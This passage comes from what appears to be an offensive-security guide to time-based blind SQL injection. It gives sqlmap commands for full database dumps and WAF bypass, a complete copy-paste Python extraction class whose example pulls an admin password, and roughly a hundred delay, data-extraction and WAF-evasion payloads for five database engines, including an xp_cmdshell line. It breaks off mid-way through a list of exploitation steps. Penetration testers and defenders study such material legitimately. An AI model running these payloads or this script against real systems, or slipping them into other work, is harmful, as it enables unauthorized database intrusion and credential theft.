**Practical impact for time-based injection:** Where sqlmap requires hours for a full database dump, Hakuin reduces total request count by 3-26x. At 5 seconds per request, this translates from hours to minutes.

**Tool:** https://github.com/pruzko/hakuin

---

## Tactics (MITRE ATT&CK)

| Tactic | Technique ID | Description |
|--------|-------------|-------------|
| Initial Access | T1190 | Exploit Public-Facing Application |
| Collection | T1005 | Data from Local System (database) |
| Credential Access | T1552.001 | Unsecured Credentials: Credentials In Files (DB) |
| Execution | T1059 | Command and Scripting Interpreter (via xp_cmdshell, COPY TO PROGRAM) |
| Persistence | T1505.003 | Server Software Component: Web Shell (post-SQLi) |
| Privilege Escalation | T1068 | Exploitation for Privilege Escalation (DB admin) |
| Defense Evasion | T1027 | Obfuscated Files or Information (WAF bypass payloads) |
| Exfiltration | T1041 | Exfiltration Over C2 Channel (character-by-character) |

---

## Tools

### sqlmap (Primary -- Time-Based Mode)

```bash
# Basic time-based scan
sqlmap -u "https://target/page?id=1" --technique=T --time-sec=5 --dbms=mysql --threads=1

# Thorough scan with WAF bypass
sqlmap -u "https://target/page?id=1" --technique=T --time-sec=5 --level=5 --risk=3 \
  --tamper=space2comment,randomcase,between --random-agent --threads=1

# POST parameter injection
sqlmap -u "https://target/login" --data="user=admin&pass=test" -p pass \
  --technique=T --time-sec=5 --dbms=postgresql

# Cookie injection
sqlmap -u "https://target/page" --cookie="TrackingId=abc123" -p TrackingId \
  --technique=T --time-sec=5 --level=3

# Header injection (X-Forwarded-For)
sqlmap -u "https://target/page" --headers="X-Forwarded-For: 1*" \
  --technique=T --time-sec=5 --level=5

# Full database dump
sqlmap -u "https://target/page?id=1" --technique=T --time-sec=5 --dump-all \
  --threads=1 --random-agent
```

**Key sqlmap parameters for time-based:**

| Flag | Purpose | Recommended |
|------|---------|-------------|
| `--technique=T` | Force time-based only | Always for time-based testing |
| `--time-sec=N` | Delay threshold (default 5) | 3 for fast networks, 10 for unstable |
| `--threads=1` | Single-threaded (critical for timing) | Always 1 for time-based |
| `--level=5` | Maximum test depth | Use for header/cookie injection |
| `--risk=3` | Include heavy/dangerous payloads | Use for WAF bypass scenarios |
| `--tamper=<scripts>` | Payload transformation | `space2comment`, `randomcase`, `between` |

### Turbo Intruder (Burp Extension)

Designed for high-performance HTTP/2 timing attacks. Used with Kettle's single-packet technique for sub-millisecond detection. Plans include t-test statistical analysis for automated detection.

### Hakuin (ML-Optimized Extraction)

```bash
pip install hakuin
```

Probabilistic language model-guided extraction. 3-26x faster than sqlmap for blind injection.

GitHub: https://github.com/pruzko/hakuin

### Ghauri (WAF Bypass Specialist)

Specifically designed for WAF bypass timing attacks. Implements multiple delay techniques per database with automatic tamper script selection.

### Custom Scripts

For advanced scenarios (HTTP/2 timing, adaptive calibration, parallel extraction), custom Python scripts with the `requests` or `httpx` library provide the most control. See the Network Jitter Mitigation section below for a complete reusable `TimingOracle` class.

---

## Network Jitter Mitigation

Network latency is not constant. A response that takes 5.2 seconds might be a genuine 5-second `SLEEP()` plus 0.2 seconds of network latency, or it might be natural server load causing a 5.2-second response time, or network congestion adding 5.2 seconds of round-trip time. False positives (natural delay mistaken for injection) and false negatives (real delay masked by network noise) are constant risks. This section provides production-quality code for statistically reliable time-based blind extraction.

### Baseline Measurement

Before injecting any delays, establish the normal response time distribution:

```python
import time
import statistics
import requests

def measure_baseline(url, params, n=10):
    """Send n benign requests, return (mean_time, stddev)"""
    times = []
    for _ in range(n):
        start = time.time()
        requests.get(url, params=params)
        times.append(time.time() - start)
    return statistics.mean(times), statistics.stdev(times)
```

### Adaptive Delay Calibration

The injected delay must be large enough to be distinguishable from natural variance. The rule of thumb: delay must be at least 5x the standard deviation above the baseline mean.

```python
def calculate_delay(baseline_mean, baseline_stddev, multiplier=5):
    """Delay must be at least 5x stddev above baseline mean"""
    return max(baseline_mean + (multiplier * baseline_stddev), 2.0)
```

**Example:** If baseline mean = 0.3s and stddev = 0.05s, then delay = max(0.3 + 5*0.05, 2.0) = max(0.55, 2.0) = 2.0 seconds. If baseline mean = 1.5s and stddev = 0.8s, then delay = max(1.5 + 5*0.8, 2.0) = max(5.5, 2.0) = 5.5 seconds.

### Multiple-Sample Majority Vote

A single measurement is unreliable. Send the same payload multiple times and use majority voting:

```python
def is_true_with_confidence(url, payload, delay, samples=5):
    """Send payload multiple times, majority vote on delay detection"""
    detections = 0
    for _ in range(samples):
        start = time.time()
        requests.get(url, params={"id": payload})
        elapsed = time.time() - start
        if elapsed >= delay * 0.8:  # 80% of expected delay
            detections += 1
    return detections > samples // 2  # majority vote
```

### Kettle Bottom-Quartile Comparison

James Kettle's technique from "Listen to the Whispers" (2024): compare the bottom quartile (lowest 25%) of response times rather than absolute values. The bottom quartile filters out noise-dominated outlier measurements caused by network congestion, GC pauses, and load spikes. Genuine timing differences persist in the fastest measurements.

```python
def kettle_comparison(baseline_times, test_times):
    """Compare bottom quartile of test vs baseline (Kettle technique)
    Eliminates outliers caused by network congestion"""
    baseline_q25 = sorted(baseline_times)[len(baseline_times) // 4]
    test_q25 = sorted(test_times)[len(test_times) // 4]
    return test_q25 - baseline_q25  # positive = likely delayed
```

### Statistical Significance Tests

For research-grade confidence, use formal statistical tests:

```python
from scipy import stats

def welch_t_test(baseline_times, injection_times):
    """Welch's t-test: no assumption of equal variance.
    Returns (t_statistic, p_value). p < 0.01 = statistically significant delay."""
    t_stat, p_value = stats.ttest_ind(baseline_times, injection_times, equal_var=False)
    return t_stat, p_value

def mann_whitney_test(baseline_times, injection_times):
    """Mann-Whitney U test: non-parametric, robust to outliers.
    Works when response time distributions are non-normal."""
    u_stat, p_value = stats.mannwhitneyu(baseline_times, injection_times, alternative='less')
    return u_stat, p_value
```

### Complete TimingOracle Class

A production-quality, copy-paste reusable class for statistically reliable time-based blind SQL injection:

```python
#!/usr/bin/env python3
"""
TimingOracle: Production-quality time-based blind SQL injection extraction.

Features:
  - Baseline measurement with statistical analysis
  - Adaptive delay calibration (5x stddev formula)
  - Multiple-sample majority vote for each condition
  - Kettle bottom-quartile comparison for noise elimination
  - Binary search character extraction
  - Full string extraction with progress tracking

Usage:
    oracle = TimingOracle("https://target/page", "id")
    oracle.calibrate()
    if oracle.test_condition("1=1"):
        password = oracle.extract_string(
            "SELECT password FROM users WHERE username='admin'"
        )
        print(f"Extracted: {password}")
"""

import time
import statistics
import requests
import sys


class TimingOracle:
    def __init__(self, url, param, delay=5, samples=5, verbose=True):
        """
        Args:
            url: Target URL (e.g., "https://target/page")
            param: Injectable parameter name (e.g., "id")
            delay: Initial delay in seconds (overridden by calibrate())
            samples: Number of samples per majority vote
            verbose: Print progress to stderr
        """
        self.url = url
        self.param = param
        self.delay = delay
        self.samples = samples
        self.verbose = verbose
        self.session = requests.Session()
        self.baseline_mean = None
        self.baseline_stddev = None
        self.baseline_times = []
        self.request_count = 0
        # Database-specific payload templates (MySQL default)
        self.sleep_template = "IF({condition}, SLEEP({delay}), 0)"
        self.substr_func = "SUBSTRING"
        self.ascii_func = "ASCII"

    def set_dbms(self, dbms):
        """Configure payload templates for target DBMS."""
        dbms = dbms.lower()
        if dbms in ("mysql", "mariadb"):
            self.sleep_template = "IF({condition}, SLEEP({delay}), 0)"
            self.substr_func = "SUBSTRING"
            self.ascii_func = "ASCII"
        elif dbms in ("postgresql", "postgres"):
            self.sleep_template = (
                "CASE WHEN ({condition}) "
                "THEN pg_sleep({delay}) ELSE pg_sleep(0) END"
            )
            self.substr_func = "SUBSTRING"
            self.ascii_func = "ASCII"
        elif dbms in ("mssql", "sqlserver"):
            self.sleep_template = (
                "IF ({condition}) WAITFOR DELAY '0:0:{delay}'"
            )
            self.substr_func = "SUBSTRING"
            self.ascii_func = "ASCII"
        elif dbms == "oracle":
            self.sleep_template = (
                "CASE WHEN ({condition}) "
                "THEN DBMS_PIPE.RECEIVE_MESSAGE('a',{delay}) ELSE 1 END"
            )
            self.substr_func = "SUBSTR"
            self.ascii_func = "ASCII"

    def _send(self, payload_value):
        """Send request with payload, return elapsed time in seconds."""
        self.request_count += 1
        start = time.time()
        try:
            self.session.get(
                self.url,
                params={self.param: payload_value},
                timeout=self.delay * 3 + 10
            )
        except requests.exceptions.Timeout:
            return self.delay * 3  # Treat timeout as maximum delay
        return time.time() - start

    def calibrate(self, n=10):
        """Measure baseline response times and calculate optimal delay.

        Sends n benign requests, computes mean + stddev, and sets
        the delay to max(mean + 5*stddev, 2.0) seconds.
        """
        if self.verbose:
            print(f"[*] Calibrating baseline with {n} requests...",
                  file=sys.stderr)

        self.baseline_times = []
        for i in range(n):
            elapsed = self._send("1")  # Benign value
            self.baseline_times.append(elapsed)
            if self.verbose:
                print(f"    Request {i+1}/{n}: {elapsed:.3f}s",
                      file=sys.stderr)

        self.baseline_mean = statistics.mean(self.baseline_times)
        self.baseline_stddev = statistics.stdev(self.baseline_times)

        # Adaptive delay: 5x stddev above mean, minimum 2 seconds
        self.delay = max(
            self.baseline_mean + (5 * self.baseline_stddev),
            2.0
        )
        self.delay = round(self.delay, 1)

        if self.verbose:
            print(f"[*] Baseline: mean={self.baseline_mean:.3f}s, "
                  f"stddev={self.baseline_stddev:.3f}s", file=sys.stderr)
            print(f"[*] Calibrated delay: {self.delay}s", file=sys.stderr)

    def test_condition(self, condition_sql):
        """Test a boolean SQL condition using majority vote.

        Args:
            condition_sql: SQL boolean expression, e.g. "1=1" or
                "ASCII(SUBSTRING(user(),1,1))>97"

        Returns:
            True if condition is TRUE in the database, False otherwise.
        """
        payload_sql = self.sleep_template.format(
            condition=condition_sql,
            delay=int(self.delay)
        )
        injection = f"' AND {payload_sql}-- -"

        detections = 0
        test_times = []

        for _ in range(self.samples):
            elapsed = self._send(injection)
            test_times.append(elapsed)
            if elapsed >= self.delay * 0.8:
                detections += 1

        # Majority vote
        is_true = detections > self.samples // 2

        # Cross-check with Kettle bottom-quartile comparison
        if len(self.baseline_times) >= 4 and len(test_times) >= 4:
            bq_delta = self._kettle_comparison(
                self.baseline_times, test_times
            )
            # If bottom-quartile delta > 50% of expected delay,
            # this corroborates the majority vote
            if bq_delta > self.delay * 0.5:
                is_true = True

        return is_true

    def _kettle_comparison(self, baseline_times, test_times):
        """Kettle bottom-quartile comparison.
        Returns the difference between bottom quartiles."""
        baseline_q25 = sorted(baseline_times)[len(baseline_times) // 4]
        test_q25 = sorted(test_times)[len(test_times) // 4]
        return test_q25 - baseline_q25

    def extract_char(self, position, subquery):
        """Extract a single character at the given position using
        binary search over printable ASCII (32-126).

        Args:
            position: 1-based character position
            subquery: SQL subquery returning the target string,
                e.g. "SELECT password FROM users WHERE username='admin'"

        Returns:
            The character at that position, or None if extraction fails.
        """
        low, high = 32, 126

        while low < high:
            mid = (low + high) // 2
            condition = (
                f"{self.ascii_func}({self.substr_func}"
                f"(({subquery}),{position},1))>{mid}"
            )
            if self.test_condition(condition):
                low = mid + 1
            else:
                high = mid

        if low == high and 32 <= low <= 126:
            return chr(low)
        return None

    def extract_string(self, subquery, max_length=100):
        """Extract a complete string from the database.

        Args:
            subquery: SQL subquery returning the target string
            max_length: Maximum characters to extract (safety limit)

        Returns:
            The extracted string.
        """
        # Phase 1: Determine string length via binary search
        length = self._find_length(subquery, max_length)
        if self.verbose:
            print(f"[*] String length: {length}", file=sys.stderr)

        # Phase 2: Extract each character
        result = []
        for pos in range(1, length + 1):
            char = self.extract_char(pos, subquery)
            if char is None:
                if self.verbose:
                    print(f"[!] Failed to extract position {pos}",
                          file=sys.stderr)
                break
            result.append(char)
            if self.verbose:
                print(f"[*] Position {pos}/{length}: '{char}' "
                      f"(extracted: {''.join(result)}) "
                      f"[{self.request_count} requests total]",
                      file=sys.stderr)

        return "".join(result)

    def _find_length(self, subquery, max_length):
        """Binary search for string length."""
        low, high = 0, max_length

        while low < high:
            mid = (low + high) // 2
            condition = f"LENGTH(({subquery}))>{mid}"
            if self.test_condition(condition):
                low = mid + 1
            else:
                high = mid

        return low


# === Example usage ===
if __name__ == "__main__":
    oracle = TimingOracle(
        url="https://target.example.com/page",
        param="id",
        samples=5
    )
    oracle.set_dbms("mysql")
    oracle.calibrate(n=10)

    # Test if injection works
    if oracle.test_condition("1=1"):
        print("[+] Injection confirmed!", file=sys.stderr)

        # Extract database version
        version = oracle.extract_string("SELECT VERSION()")
        print(f"[+] Database version: {version}")

        # Extract admin password
        password = oracle.extract_string(
            "SELECT password FROM users WHERE username='admin'"
        )
        print(f"[+] Admin password: {password}")
    else:
        print("[-] Injection not confirmed", file=sys.stderr)
```

### Decision Flowchart: When to Increase Delay vs. Samples

```
Start: Test condition returns ambiguous result (2/5 or 3/5 detections)
  |
  v
Is baseline stddev > 0.5 * delay?
  |                    |
  YES                  NO
  |                    |
  v                    v
Increase delay       Increase samples
(delay *= 1.5)       (samples += 2)
  |                    |
  v                    v
Recalibrate          Re-test condition
  |                    |
  v                    v
Still ambiguous?     Still ambiguous?
  |        |          |        |
  YES      NO         YES      NO
  |        |          |        |
  v        v          v        v
Increase  Accept   Switch to  Accept
delay     result   Kettle     result
again              bottom-Q
                   comparison
                   with 30
                   samples
```

**Rules of thumb:**
- If baseline stddev is high relative to delay: increase delay first
- If baseline stddev is low but results are inconsistent: increase samples first
- If both fail: switch to Kettle bottom-quartile comparison with 30 samples per measurement
- If all fail: the endpoint may have async/queued processing where the delay occurs in the background and the HTTP response returns immediately -- time-based blind will not work for this endpoint

---

## Payload Crafting

### MySQL / MariaDB Delays (20 payloads)

| # | Payload | Function | Expected Delay | Conditional |
|---|---------|----------|---------------|-------------|
| 1 | `' AND SLEEP(5)-- -` | SLEEP | 5s | No |
| 2 | `' OR SLEEP(5)-- -` | SLEEP | 5s | No (always triggers) |
| 3 | `(SELECT 1 FROM (SELECT SLEEP(5))A)` | SLEEP | 5s | No (subquery) |
| 4 | `1'=sleep(5)='1` | SLEEP | 5s | No (chained equality) |
| 5 | `' AND IF(1=1, SLEEP(5), 0)-- -` | IF+SLEEP | 5s if TRUE | Yes |
| 6 | `' AND IF({cond}, SLEEP(5), 0)-- -` | IF+SLEEP | 5s if TRUE | Yes (template) |
| 7 | `'XOR(IF(NOW()=SYSDATE(),SLEEP(5),0))OR'` | XOR+SLEEP | 5s | Yes (NOW=SYSDATE always true) |
| 8 | `' OR ELT(1=1, SLEEP(5))-- -` | ELT+SLEEP | 5s | Yes |
| 9 | `RLIKE SLEEP(5)` | RLIKE+SLEEP | 5s | No |
| 10 | `/**/xor/**/sleep(5)` | XOR+SLEEP | 5s | No (comment obfuscated) |
| 11 | `or (sleep(5)+1) limit 1-- -` | SLEEP | 5s | No |
| 12 | `' AND BENCHMARK(10000000, MD5('x'))-- -` | BENCHMARK | ~5s (CPU-dependent) | No |
| 13 | `' AND BENCHMARK(10000000, SHA1('test'))-- -` | BENCHMARK | ~7s (CPU-dependent) | No |
| 14 | `' AND IF({cond}, BENCHMARK(10000000,MD5('x')), 0)-- -` | IF+BENCHMARK | ~5s if TRUE | Yes |
| 15 | `' OR GET_LOCK('sqli', 5)-- -` | GET_LOCK | 5s | No (blocks if lock held) |
| 16 | `' OR MAKE_SET(1, SLEEP(5))-- -` | MAKE_SET+SLEEP | 5s | Yes |
| 17 | `' AND IF(ASCII(SUBSTRING(DATABASE(),{pos},1))>{mid}, SLEEP(5), 0)-- -` | Extraction | 5s if TRUE | Yes (binary search) |
| 18 | `' AND IF(SUBSTRING(user(),1,1)='{c}', SLEEP(5), 0)-- -` | Extraction | 5s if match | Yes (linear search) |
| 19 | `' AND (SELECT SLEEP(5) FROM DUAL WHERE DATABASE() LIKE '{pattern}')#` | DUAL+SLEEP | 5s if match | Yes (LIKE) |
| 20 | `' AND IF(MID((SELECT file_priv FROM mysql.user WHERE user='root'),1,1)='Y', SLEEP(5), 0)-- -` | Privilege check | 5s if FILE_PRIV | Yes |

### PostgreSQL Delays (15 payloads)

| # | Payload | Function | Expected Delay | Conditional |
|---|---------|----------|---------------|-------------|
| 21 | `'; SELECT pg_sleep(5)--` | pg_sleep | 5s | No |
| 22 | `' \|\| pg_sleep(5)--` | pg_sleep | 5s | No (concat) |
| 23 | `AND 1=(SELECT 1 FROM pg_sleep(5))` | pg_sleep | 5s | No (subquery) |
| 24 | `AND 'x'\|\|pg_sleep(5)='x'` | pg_sleep | 5s | No (string equality) |
| 25 | `'; SELECT pg_sleep_for('5 seconds')--` | pg_sleep_for | 5s | No (PG >= 15) |
| 26 | `'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--` | CASE+pg_sleep | 5s if TRUE | Yes |
| 27 | `'; SELECT CASE WHEN ({cond}) THEN pg_sleep(5) ELSE pg_sleep(0) END--` | CASE+pg_sleep | 5s if TRUE | Yes (template) |
| 28 | `'; SELECT CASE WHEN ASCII(SUBSTRING(({subq}),{pos},1))>{mid} THEN pg_sleep(5) ELSE pg_sleep(0) END--` | Extraction | 5s if TRUE | Yes (binary search) |
| 29 | `'; SELECT CASE WHEN SUBSTRING(datname,1,1)='{c}' THEN pg_sleep(5) ELSE pg_sleep(0) END FROM pg_database LIMIT 1--` | DB enum | 5s if match | Yes |
| 30 | `'; SELECT CASE WHEN (username='administrator' AND LENGTH(password)>{n}) THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users--` | Length check | 5s if TRUE | Yes |
| 31 | `'; SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,{pos},1)='{c}') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users--` | Data extraction | 5s if match | Yes |
| 32 | `AND 1=(SELECT COUNT(*) FROM GENERATE_SERIES(1, 5000000))` | GENERATE_SERIES | ~5-10s | No (heavy query) |
| 33 | `'; WITH d AS (SELECT 5 AS v) SELECT pg_sleep(v) FROM d;--` | CTE+pg_sleep | 5s | No (variable) |
| 34 | `' OR (SELECT dblink_connect('host=10.255.255.1 dbname=x connect_timeout=5'))-- -` | dblink timeout | 5s | No (non-routable IP) |
| 35 | `AND (SELECT COUNT(*) FROM pg_catalog.pg_class A, pg_catalog.pg_class B, pg_catalog.pg_class C) > 0` | Cartesian | Variable | No (heavy query) |

### MSSQL / SQL Server Delays (15 payloads)

| # | Payload | Function | Expected Delay | Conditional |
|---|---------|----------|---------------|-------------|
| 36 | `'; WAITFOR DELAY '0:0:5'--` | WAITFOR DELAY | 5s | No |
| 37 | `1; WAITFOR DELAY '0:0:5'--` | WAITFOR DELAY | 5s | No (numeric) |
| 38 | `'); WAITFOR DELAY '0:0:5'--` | WAITFOR DELAY | 5s | No (paren) |
| 39 | `')); WAITFOR DELAY '0:0:5'--` | WAITFOR DELAY | 5s | No (double paren) |
| 40 | `'; WAITFOR DELAY '0:0:0.5'--` | WAITFOR DELAY | 0.5s | No (fractional) |
| 41 | `'; IF (1=1) WAITFOR DELAY '0:0:5'--` | IF+WAITFOR | 5s if TRUE | Yes |
| 42 | `'; IF ({cond}) WAITFOR DELAY '0:0:5'--` | IF+WAITFOR | 5s if TRUE | Yes (template) |
| 43 | `'; IF SYSTEM_USER='sa' WAITFOR DELAY '0:0:5'--` | SA check | 5s if sa | Yes |
| 44 | `'; IF (SELECT IS_SRVROLEMEMBER('sysadmin'))=1 WAITFOR DELAY '0:0:5'--` | Role check | 5s if sysadmin | Yes |
| 45 | `'; IF ASCII(SUBSTRING(DB_NAME(),{pos},1))>{mid} WAITFOR DELAY '0:0:5'--` | Extraction | 5s if TRUE | Yes (binary search) |
| 46 | `'; IF (ASCII(SUBSTRING((SELECT TOP 1 name FROM sysobjects WHERE xtype='U'),{pos},1))>{mid}) WAITFOR DELAY '0:0:5'--` | Table enum | 5s if TRUE | Yes |
| 47 | `'; DECLARE @s VARCHAR(8000) SELECT @s=DB_NAME() IF(ASCII(SUBSTRING(@s,{pos},1))&(POWER(2,{bit})))>0 WAITFOR DELAY '0:0:5'--` | Bitwise | 5s if bit=1 | Yes (Anley) |
| 48 | `'; WAITFOR TIME '23:59:59'--` | WAITFOR TIME | Until time | No (absolute) |
| 49 | `'; EXEC xp_cmdshell 'ping -n 6 127.0.0.1'--` | xp_cmdshell | ~5s | No (requires sysadmin) |
| 50 | `'; WAITFOR DELAY '0:0:'+CHAR(53);--` | CHAR concat | 5s | No (WAF bypass) |

### Oracle Delays (10 payloads)

| # | Payload | Function | Expected Delay | Conditional |
|---|---------|----------|---------------|-------------|
| 51 | `AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)` | DBMS_PIPE | 5s | No |
| 52 | `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('x',5)--` | DBMS_PIPE | 5s | No (string context) |
| 53 | `AND 1337=(CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',5) ELSE 1337 END)` | CASE+DBMS_PIPE | 5s if TRUE | Yes |
| 54 | `' \|\| (SELECT CASE WHEN (1=1) THEN 'a'\|\|DBMS_PIPE.RECEIVE_MESSAGE('x',5) ELSE NULL END FROM dual)--` | PortSwigger form | 5s if TRUE | Yes |
| 55 | `AND 1=(SELECT CASE WHEN ASCII(SUBSTR(user,{pos},1))>{mid} THEN DBMS_PIPE.RECEIVE_MESSAGE('x',5) ELSE 1 END FROM dual)` | Extraction | 5s if TRUE | Yes |
| 56 | `AND 1=(SELECT CASE WHEN ASCII(SUBSTR((SELECT banner FROM v$version WHERE ROWNUM=1),{pos},1))>{mid} THEN DBMS_PIPE.RECEIVE_MESSAGE('x',5) ELSE 1 END FROM dual)` | Version extraction | 5s if TRUE | Yes |
| 57 | `BEGIN DBMS_LOCK.SLEEP(5); END;--` | DBMS_LOCK | 5s | No (PL/SQL only, stacked queries required) |
| 58 | `BEGIN DBMS_SESSION.SLEEP(5); END;--` | DBMS_SESSION | 5s | No (Oracle >= 18c, PL/SQL only) |
| 59 | `AND (SELECT COUNT(*) FROM all_objects A, all_objects B, all_objects C) > 0` | Cartesian | Variable | No (heavy query) |
| 60 | `' OR (SELECT COUNT(*) FROM (SELECT 1 FROM dual CONNECT BY LEVEL <= 5000000)) > 0-- -` | CONNECT BY | Variable | No (heavy query) |

### SQLite Delays (5 payloads)

| # | Payload | Function | Expected Delay | Conditional |
|---|---------|----------|---------------|-------------|
| 61 | `AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))` | RANDOMBLOB chain | ~5s (CPU-dependent) | No |
| 62 | `AND 1337=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(1000000000/2))))` | RANDOMBLOB chain | ~10s | No |
| 63 | `AND CASE WHEN (1=1) THEN LIKE('A',UPPER(HEX(RANDOMBLOB(500000000/2)))) ELSE 0 END` | Conditional RANDOMBLOB | ~5s if TRUE | Yes |
| 64 | `AND CASE WHEN UNICODE(SUBSTR(({subq}),{pos},1))>{mid} THEN LIKE('A',UPPER(HEX(RANDOMBLOB(500000000/2)))) ELSE 0 END` | Extraction | ~5s if TRUE | Yes (binary search) |
| 65 | `AND LENGTH(ZEROBLOB(800000000)) > 0` | ZEROBLOB | Variable | No |

### Heavy Queries -- All Databases (10 payloads)

| # | Payload | Database | Expected Delay |
|---|---------|----------|---------------|
| 66 | `AND (SELECT COUNT(*) FROM information_schema.columns A, information_schema.columns B, information_schema.columns C) > 0` | MySQL/MSSQL | 5-15s |
| 67 | `AND (SELECT COUNT(*) FROM sysusers AS s1, sysusers AS s2, sysusers AS s3, sysusers AS s4, sysusers AS s5, sysusers AS s6, sysusers AS s7, sysusers AS s8) > 0` | MSSQL | ~14s (Chema Alonso) |
| 68 | `AND (SELECT COUNT(*) FROM GENERATE_SERIES(1, 10000000)) > 0` | PostgreSQL | ~5-10s |
| 69 | `AND (SELECT COUNT(*) FROM all_objects A, all_objects B, all_objects C) > 0` | Oracle | 5-15s |
| 70 | `AND (SELECT COUNT(*) FROM all_users A, all_users B, all_users C, all_users D) > 0` | Oracle | Variable |
| 71 | `AND (SELECT COUNT(*) FROM MSysAccessObjects AS T1, MSysAccessObjects AS T2, MSysAccessObjects AS T3, MSysAccessObjects AS T4, MSysAccessObjects AS T5, MSysAccessObjects AS T6, MSysAccessObjects AS T7, MSysAccessObjects AS T8, MSysAccessObjects AS T9, MSysAccessObjects AS T10) > 0` | MS Access | ~6s (Chema Alonso) |
| 72 | `WITH RECURSIVE r(n) AS (SELECT 1 UNION ALL SELECT n+1 FROM r WHERE n < 5000000) SELECT COUNT(*) FROM r` | PostgreSQL/SQLite/MSSQL | 5-15s |
| 73 | `AND EXISTS(SELECT COUNT(*) FROM information_schema.columns A, information_schema.schemata B, information_schema.schemata C GROUP BY MID(NOW(),1))` | MySQL | ~5-10s |
| 74 | `AND (SELECT COUNT(*) FROM pg_catalog.pg_class A, pg_catalog.pg_class B, pg_catalog.pg_class C) > 0` | PostgreSQL | Variable |
| 75 | `AND (SELECT COUNT(*) FROM (SELECT 1 FROM dual CONNECT BY LEVEL <= 5000000)) > 0` | Oracle | Variable |

### WAF Evasion Payloads (24 techniques)

| # | Technique | Payload Example | Bypasses |
|---|-----------|----------------|----------|
| 76 | BENCHMARK substitution | `' OR BENCHMARK(10000000, MD5('A'))-- -` | SLEEP keyword filter |
| 77 | MySQL version comments | `' OR /*!50000SLEEP*/(5)-- -` | Comment-unaware WAFs |
| 78 | Split version comments | `' OR /*!50000SL*//*!50000EEP*/(5)-- -` | Keyword reconstruction |
| 79 | CASE WHEN instead of IF | `' OR (SELECT CASE WHEN (1=1) THEN SLEEP(5) ELSE 0 END)-- -` | IF keyword filter |
| 80 | Inline comment injection | `' OR SL/**/EEP(5)-- -` | Regex-based keyword detection |
| 81 | Hex encoding | `'; SET @s=0x534C45455028352900; PREPARE stmt FROM @s; EXECUTE stmt;-- -` | Literal string matching |
| 82 | Variable-based delay | `'; SET @d=5; SELECT SLEEP(@d);-- -` | Numeric literal detection |
| 83 | WAITFOR string concat | `'; WAITFOR DELAY '0:0:'+CHAR(53);-- -` | WAITFOR argument filter |
| 84 | Whitespace alternatives | `'%09OR%09SLEEP(5)-- -` | Space-based tokenization |
| 85 | Case variation | `' AnD sLeEp(5)-- -` | Case-sensitive patterns |
| 86 | URL encoding | `%53LEEP(5)` or `%53%4C%45%45%50(5)` | Literal keyword match |
| 87 | Double URL encoding | `%2553LEEP(5)` | Single-decode WAFs |
| 88 | Keyword nesting | `SLSLEEP(10)EEP(10)` | Single-pass strip |
| 89 | HTTP Parameter Pollution | `/?id=1;WAITFOR/*&id=*/DELAY '0:0:5'--` | Per-parameter inspection |
| 90 | Chunked Transfer | Split payload across chunks | Chunk-unaware WAFs |
| 91 | JSON operator bypass | `' AND JSON_EXTRACT('{"a":1}','$.a')=1 AND SLEEP(5)-- -` | JSON-unaware WAFs (Claroty Team82) |
| 92 | PostgreSQL JSON bypass | `' AND '{"b":2}'::jsonb <@ '{"a":1,"b":2}'::jsonb AND CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--` | JSON containment operator |
| 93 | MSSQL JSON bypass | `'; IF JSON_VALUE('{"a":"1"}','$.a')='1' WAITFOR DELAY '0:0:5'--` | JSON function (SQL Server 2016+) |
| 94 | Scientific notation | `' OR 1e0AND SLEEP(5)-- -` | Whitespace-based parsing |
| 95 | GET_LOCK bypass | `' OR GET_LOCK('sqli_lock', 5)-- -` | Delay function filters |
| 96 | ELT/FIELD function | `' OR SLEEP(FIELD(SUBSTRING(@@version,1,1),'4','5','6','7','8'))-- -` | Conditional logic filters |
| 97 | PREPARE/EXECUTE from hex | `'; SET @s=CONCAT('SL','EE','P(5)'); PREPARE stmt FROM @s; EXECUTE stmt;-- -` | Static function name detection |
| 98 | Encoding chains | `' OR SLEEP(CAST(X'35' AS UNSIGNED))-- -` | Numeric argument detection |
| 99 | Unicode normalization | `' OR SLEEP(5)-- -` (with U+02BC instead of U+0027) | ASCII-only matching |

### Binary Search Templates (5 -- one per DB)

**MySQL:**
```sql
' AND IF(ASCII(SUBSTRING(({subquery}),{position},1))>{midpoint}, SLEEP({delay}), 0)-- -
```

**PostgreSQL:**
```sql
'; SELECT CASE WHEN ASCII(SUBSTRING(({subquery}),{position},1))>{midpoint} THEN pg_sleep({delay}) ELSE pg_sleep(0) END--
```

**MSSQL:**
```sql
'; IF ASCII(SUBSTRING(({subquery}),{position},1))>{midpoint} WAITFOR DELAY '0:0:{delay}'--
```

**Oracle:**
```sql
AND 1=(SELECT CASE WHEN ASCII(SUBSTR(({subquery}),{position},1))>{midpoint} THEN DBMS_PIPE.RECEIVE_MESSAGE('x',{delay}) ELSE 1 END FROM dual)
```

**SQLite:**
```sql
AND CASE WHEN UNICODE(SUBSTR(({subquery}),{position},1))>{midpoint} THEN LIKE('A',UPPER(HEX(RANDOMBLOB(500000000/2)))) ELSE 0 END
```

---

## Exploitation (10 Steps)

### Step 1: Identify Injection Point

Test all parameters with unconditional delays. Watch for response time anomalies.

### Step 2: Confirm Conditional Logic

Send TRUE (should delay) and FALSE (should not delay) conditions. Both must behave as expected.

### Step 3: Fingerprint Database Engine

Inject database-specific delay functions. The one that delays reveals the backend:

```sql
SLEEP(5)            -- MySQL (delays = MySQL)
WAITFOR DELAY       -- MSSQL (delays = SQL Server)
pg_sleep(5)         -- PostgreSQL (delays = PostgreSQL)
DBMS_PIPE.RECEIVE_MESSAGE  -- Oracle (delays = Oracle)
RANDOMBLOB chain    -- SQLite (delays = SQLite)
```

### Step 4: Determine Current User

```sql
-- MySQL: extract user() character by character
IF(ASCII(SUBSTRING(user(),{pos},1))>{mid}, SLEEP(5), 0)

-- PostgreSQL: extract current_user
CASE WHEN ASCII(SUBSTRING(current_user,{pos},1))>{mid} THEN pg_sleep(5) ELSE pg_sleep(0) END

-- MSSQL: extract SYSTEM_USER
IF ASCII(SUBSTRING(SYSTEM_USER,{pos},1))>{mid} WAITFOR DELAY '0:0:5'
```

### Step 5: Enumerate Database Names

```sql
